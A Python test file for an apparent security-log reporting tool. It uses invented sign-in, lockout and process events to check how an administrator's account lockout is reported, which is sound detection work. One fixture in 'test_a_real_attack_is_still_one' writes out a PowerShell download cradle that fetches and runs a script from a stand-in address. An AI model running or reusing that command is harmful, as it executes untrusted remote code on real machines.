"""A case about an ordinary administrator whose account the sign-in server locked out: the report is about the
lockout, and the account's daily work is neither a list of detections nor a compromise. Invented fixtures only."""
import base64
import json
import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from relevance_case import T0, _win_4624, _win_4625, _win_4688  # noqa: E402
from test_relevance import APP, Case  # noqa: E402

HOUR = 3600


def special(t, host, acct, lid):
    return {"_time": str(t), "index": "sec", "sourcetype": "xmlwineventlog", "host": host,
            "_raw": f"<Event><System><EventID>4672</EventID><Computer>{host}</Computer></System><EventData>"
                    f"<Data Name='SubjectUserName'>{acct}</Data><Data Name='SubjectDomainName'>CORP</Data>"
                    f"<Data Name='SubjectLogonId'>{lid}</Data><Data Name='PrivilegeList'>SeDebugPrivilege</Data>"
                    f"</EventData></Event>"}


def lockout(t, acct, ip="198.51.100.7", count=5, xml=True, result="Failure"):
    """The sign-in server's own lockout notice, as its public documentation shows it: XML or key=value."""
    fields = [("AuditType", "ExtranetLockout"), ("AuditResult", result), ("FailureType", "ExtranetLockoutError"),
              ("ErrorCode", "AccountRestrictedAudit"), ("UserId", f"CORP\\{acct}"), ("NetworkLocation", "Extranet"),
              ("IpAddress", f"{ip},192.0.2.1"), ("CurrentBadPasswordCount", count), ("ConfigBadPasswordCount", 5)]
    head = "<AuditBase xsi:type=\"ExtranetLockoutAudit\"> "
    if xml:
        body = (head + "".join(f"<{k}>{v}</{k}>" for k, v in fields)).replace("<", "&lt;").replace(">", "&gt;")
        raw = ("<Event><System><Provider Name='AD FS Auditing'/><EventID>1210</EventID>"
               "<Computer>login-01.corp.example</Computer><Security UserID='CORP\\svc-login$'/></System>"
               f"<EventData><Data>{body}</Data></EventData></Event>")
    else:
        raw = ("Name='AD FS Auditing' EventID=1210 Computer=login-01.corp.example UserID='CORP\\svc-login$' " + head
               + " ".join(f"{k}='{v}'" for k, v in fields))
    return {"_time": str(t), "index": "sec", "sourcetype": "xmlwineventlog", "host": "login-01.corp.example", "_raw": raw}


def request(t, st, n, acct, status=200):
    return {"_time": str(t), "index": "web", "sourcetype": st, "host": f"{st[-3:]}-01.corp.example",
            "_raw": json.dumps({"correlation_id": f"01HX{n:022d}", "service": st[-3:], "username": acct,
                                "method": "GET", "path": "/projects", "status": status})}


def daily_work(acct="jdoe"):
    rows = []
    for d in range(4):
        for i in range(12):
            t, host, lid = T0 + d * 24 * HOUR + i * 600, f"srv-{i:02d}.corp.example", f"0x{d:02x}{i:04x}"
            rows += [_win_4624(t, host, acct, "192.0.2.10", "ws-01", lid), special(t, host, acct, lid),
                     _win_4688(t + 5, host, acct, "0x1a0", "0x10", lid, "cmd.exe /c dir")]
    for n in range(40):
        t = T0 + n * 1800
        rows += [request(t, "corp:gateway", n, acct), request(t + 1, "corp:backend", n, acct, 500 if n % 10 == 0 else 200)]
    return rows


def mistyped(t, n, acct="jdoe"):
    return [_win_4625(t + 20 * i, APP, acct, "192.0.2.10", "ws-01", "0xc000006a") for i in range(n)] \
        + [_win_4624(t + 20 * n + 5, APP, acct, "192.0.2.44", "ws-02")]


def lockouts(**kw):
    """Two bursts, of 90 and 45 minutes."""
    return [lockout(T0 + 50 * HOUR + i * 20, "jdoe", **kw) for i in range(270)] \
        + [lockout(T0 + 62 * HOUR + i * 30, "jdoe", **kw) for i in range(90)]


class OrdinaryAccountTest(Case):
    def opening(self, md):
        return md.split("## What happened")[1].split("### Most likely scenario")[0]

    def test_the_report_is_about_the_lockout_and_calls_nothing_a_compromise(self):
        for xml in (True, False):
            with self.subTest(xml=xml):
                _, _, ep, md = self.report(["jdoe"], daily_work() + mistyped(T0 + 49 * HOUR, 4) + lockouts(xml=xml))
                opening = self.opening(md)
                self.assertIn("The sign-in server refused 360 sign-ins of jdoe as locked out", opening)
                self.assertIn("in 2 bursts", opening)
                self.assertIn("198.51.100.7", opening)
                self.assertIn("4 other logons failed on a wrong password", opening)
                self.assertEqual(self.snap["behaviour"]["lead"]["kind"], "refused_account")
                self.assertNotIn("ompromise activity", md)
                self.assertNotIn("no account was locked", md)

    def test_daily_work_is_counted_once_and_is_no_detection(self):
        res, _, ep, md = self.report(["jdoe"], daily_work() + mistyped(T0 + 49 * HOUR, 4))
        self.assertEqual([t for t in self.titles(ep) if "correlation_id" in t or "privileges" in t
                          or "failed attempts" in t], [])
        line = next(x for x in md.splitlines() if x.startswith("Ordinary activity"))
        self.assertIn("40 application requests followed from one service to another, 4 of them failing", line)
        self.assertRegex(line, r"administrator logons on 12 hosts")
        rules = [f["rule"] for f in res["all_findings"]]             # the workbook keeps every one
        self.assertEqual(rules.count("tracing.chain") + rules.count("tracing.failure"), 40)
        self.assertNotIn("ompromise activity", md)
        self.assertIn("No evidence of compromise", md)
        self.assertIn("; 3 sources read; ", md)                      # those whose events were only counted too
        self.assertNotIn("failed attempts", self.opening(md))

    def test_guessing_before_a_logon_is_still_high(self):
        *_, ep, md = self.report(["jdoe"], daily_work() + mistyped(T0 + 49 * HOUR, 15))
        self.assertIn("Logon after failed attempts", self.titles(ep))

    def test_each_locked_account_has_its_own_count(self):
        def times(acct, n):
            return [lockout(T0 + 50 * HOUR + i * 20, acct, ip="198.51.100.7" if acct == "jdoe" else "198.51.100.8")
                    for i in range(n)]
        kate = {1: times("kate", 30)}
        *_, md = self.report(["jdoe", "kate"], daily_work() + times("jdoe", 50), others=kate)
        self.assertIn("refused 50 sign-ins of jdoe as locked out", md)
        self.assertIn("refused 30 sign-ins of kate as locked out", md)
        self.assertEqual({r["account"]: r["refused"] for r in self.res["logons"]["refused"]}, {"jdoe": 50, "kate": 30})
        # an account the app added by itself is not what the case is about, though its notices look the same
        *_, md = self.report(["jdoe", {"value": "kate", "expanded": True}],
                             daily_work() + times("jdoe", 50), others=kate)
        self.assertEqual({r["account"]: r["refused"] for r in self.res["logons"]["refused"]}, {"jdoe": 50})
        # the server's own search returns both accounts' in one count: whose each was is not made up
        both = [lockout(T0 + 50 * HOUR + i * 1200 + 2 * HOUR * (a == "kate"), a)
                for a in ("jdoe", "kate") for i in range(6)]
        *_, md = self.report(["login-01.corp.example", "jdoe", "kate"], both)
        self.assertEqual({r["account"]: r["refused"] for r in self.res["logons"]["refused"]}, {"jdoe and kate": 12})
        self.assertIn("The count may hold other accounts of this case.", md)

    def test_a_guessed_password_is_neither_ordinary_nor_an_expired_one(self):
        burst = mistyped(T0 + 49 * HOUR, 15)
        for rows, failed in ((burst, 15), (burst + lockouts(), 15), (mistyped(T0 + 49 * HOUR, 60)[:-1], 60)):
            with self.subTest(events=len(rows)):
                *_, md = self.report(["jdoe"], daily_work() + rows)
                self.assertNotIn("No evidence of compromise", md)
                self.assertNotIn("fits an outdated or expired password", md)
                if failed == 15:
                    self.assertNotEqual((self.snap["behaviour"]["lead"] or {}).get("kind"), "refused_account")
                    self.assertIn("Severity high", self.snap["behaviour"]["status_line"])

    def test_a_remote_shell_is_told_and_makes_no_compromise(self):
        def shell(t, text, lid):
            return _win_4688(T0 + t, APP, "jdoe", "0x1b0", "0x10", lid, text)
        clock = base64.b64encode("Get-Date".encode("utf-16-le")).decode()
        *_, ep, md = self.report(["jdoe"], daily_work() + [
            shell(49 * HOUR, f"powershell -w hidden -enc {clock}", "0x99"),
            shell(49 * HOUR + 60, "powershell -c \"Enter-PSSession -ComputerName srv-03.corp.example\"", "0x99")])
        self.assertTrue([t for t in self.titles(ep) if "PowerShell" in t], self.titles(ep))
        self.assertNotIn("ompromise activity", md)

    def test_a_real_attack_is_still_one(self):
        shell = _win_4688(T0 + 49 * HOUR, APP, "jdoe", "0x1b0", "0x10", "0x99",
                          "powershell -c \"IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a.ps1')\"")
        self.report(["jdoe"], daily_work() + [shell])
        self.assertEqual(self.snap["behaviour"]["lead"]["kind"], "compromise")

    def test_a_longer_name_that_holds_the_accounts_is_somebody_else(self):
        for other in ("adm-jdoe", "jdoe.adm", "a.jdoe@corp.example", "jdoe-admin"):
            for xml in (True, False):
                with self.subTest(other=other, xml=xml):
                    rows = daily_work() + [lockout(T0 + 50 * HOUR + i * 20, other, xml=xml) for i in range(80)]
                    self.assertNotIn("as locked out", self.report(["jdoe"], rows)[3])
        *_, md = self.report(["jdoe"], daily_work()
                             + [lockout(T0 + 50 * HOUR + i * 20, "jdoe") for i in range(50)]
                             + [lockout(T0 + 50 * HOUR + i * 20 + 5, "adm-jdoe") for i in range(80)])
        self.assertIn("refused 50 sign-ins of jdoe as locked out", md)

    def test_a_notice_about_somebody_else_is_not_the_accounts(self):
        *_, md = self.report(["jdoe"], daily_work() + [lockout(T0 + 50 * HOUR + i * 20, "kate") for i in range(50)])
        self.assertNotIn("sign-in server refused", md)


if __name__ == "__main__":
    unittest.main()
